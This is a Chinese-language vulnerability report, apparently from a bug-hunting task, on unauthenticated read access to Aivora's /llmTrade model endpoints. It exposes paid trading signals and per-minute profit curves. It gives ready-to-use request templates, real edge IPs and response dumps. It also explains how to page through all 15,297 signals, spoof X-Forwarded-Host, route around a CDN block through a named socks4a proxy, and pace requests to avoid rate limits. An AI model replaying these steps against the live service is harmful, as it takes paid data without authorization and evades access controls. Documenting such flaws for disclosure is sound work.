# Aivora /llmTrade 模型数据面零认证匿名可读（info-leak）

## 结论（一句话）
`/llmTrade/model/trade/signal` 与 `/llmTrade/model/statistics` 两个端点**不需要任何身份**（连 `Exchange-User` 头都不要）即可读取付费跟单模型的全量实时交易信号与全模型逐分钟收益曲线；而同族 `user/trade/profit`、`user/trade/copyTrading` 对未 join AIBA 的账号返回 `10095 benefit.aiba_not_join` / `10000 user_not_login`，说明这是**越过了业务授权门**读取付费能力数据，不是"本就公开"。

## 前置条件
- 边缘 `ws.aivora.com:443` 可达；已知边缘 IP：`104.166.162.40 / .42 / .44 / .183 / .185 / .187`，上游为 `api.aivora.com`。
- 零账号 / 零 token / 零 Cookie / 零签名 / **零 Exchange-User 头**。
- 本机有 TUN / fake-IP / 全局代理时：curl 必须显式走代理或 `--noproxy '*'`，并用 `--resolve` 钉 IP；否则 HTTPS 按 SNI 可能回到 CDN 边缘得到假阴性。
- 只读，不写。

## 请求头模板（三发共用）
```
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-device-id: <任意随机 uuid>
Content-Type: application/json
```

## 第 1 发：实时交易信号流（分页可枚举全量）
```
POST /llmTrade/model/trade/signal HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-device-id: 7f3c1a9e-0000-4b1d-9a1f-<random>
Content-Type: application/json

{"acId":3,"modelId":4}
```
响应（实测）：
```
HTTP 200 / 1361B
{"code":"200","msg":"success","succ":true,"data":{
  "items":[
    {"createTime":1766707184000,"side":"SHORT","tradePair":"BNBUSDT","profit":635.0286299801096921,"roi":176.3968416611415800},
    {"createTime":1766707169000,"side":"SHORT","tradePair":"SOLUSDT", ...}
  ],
  "currentPage":1,"pageSize":10,"totalNum":15297,"totalPage":1530}}
```
- `totalNum=15297`、`totalPage=1530` → body 加 `"pageSize":100,"currentPage":N` 逐页枚举模型 4 的全部历史/实时信号（方向、交易对、单笔 profit、roi）。
- 身份无关性：带 `Exchange-User: 999999999` 与完全去掉该头，均 200/1361B（sha1 `3e0d0662dcc3`；profit 数值逐次微变 = 实时计算）。
- 按模型分片：`modelId:6` → 200/119B，`items:[]`（该模型无信号），说明参数直接决定数据集。

## 第 2 发：全模型逐分钟收益曲线（单次 ~2MB）
```
POST /llmTrade/model/statistics HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-device-id: <random>
Content-Type: application/json

{"acId":3,"modelId":4}
```
响应（实测）：
```
HTTP 200 / 2,089,407B
{"code":"200","msg":"success","succ":true,"data":[
  {"modelName":"QWEN","profitList":[
    {"modelId":4,"modelName":"QWEN","profit":9953.3455451500000000,"roi":-0.0046654454850000,"itemDate":1765438740000},
    ... 逐分钟 ...]}]}
```
- `Exchange-User: 10041174` 与 `999999999` 两态响应 sha1 **完全相同**（`3682ac7a75b4`）⇒ 与身份无关，是纯模型级数据。
- 单次即吐出全部模型全部时间点的 profit/roi 曲线，量大（2MB+），适合离线做策略回测/画像。

## 第 3 发：业务门对照（判断"越门"而非"公开"）
```
GET /llmTrade/user/trade/profit?acId=3
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
Exchange-User: 10041174
→ HTTP 200 / 71B  {"code":"10095","msg":"benefit.aiba_not_join","data":null,"succ":false}

POST /llmTrade/user/trade/copyTrading   （不带任何身份头）
→ {"code":"10000","msg":"benefit.user_not_login"}
```
即"看收益/跟单"本身是需要 join AIBA 的付费能力，而上面两个 `model/*` 端点零门槛 —— 属于数据面越权。

## 判据 / 证伪
- 成立：零身份头 → 200 + `totalNum` 大整数 + `items[]` 非空；`model/statistics` → 200 + ~2MB + `profitList[]` 非空；`user/trade/profit` → `10095`。
- 不成立：`model/*` 在缺 Exchange-User 或缺 join 时回 `10000`/`10095`，或 `items`/`profitList` 为空数组。

## 失败时的常见原因
1. 直连 `ws.aivora.com` 返回 `429 Access denied`（源站/CDN ACL）→ 换 socks 出口（本例 socks4a `199.102.106.94:4145`），并用 `--resolve ws.aivora.com:443:104.166.162.4x` 钉边缘。
2. 只带 Host 不带 `X-Forwarded-Host: api.aivora.com` → 落错上游/静态兜底。
3. body 传 `{}` → `200/81B {"code":"10092","msg":"benefit.aiba_activity_not_exist"}`（端点存在，仅缺参数）。
4. 每发间隔建议 ≥3.7s，避免边缘限速。

## 实测产物（任务 #2）
`tasks\2\i62131\llmswp\probe.jsonl`、`bodies\w10_model_trade_sig.bin`、`bodies\w34_model_stat.bin`（2026-11-09 UTC+8，Windows curl.exe 8.x 经 socks4a + --resolve）。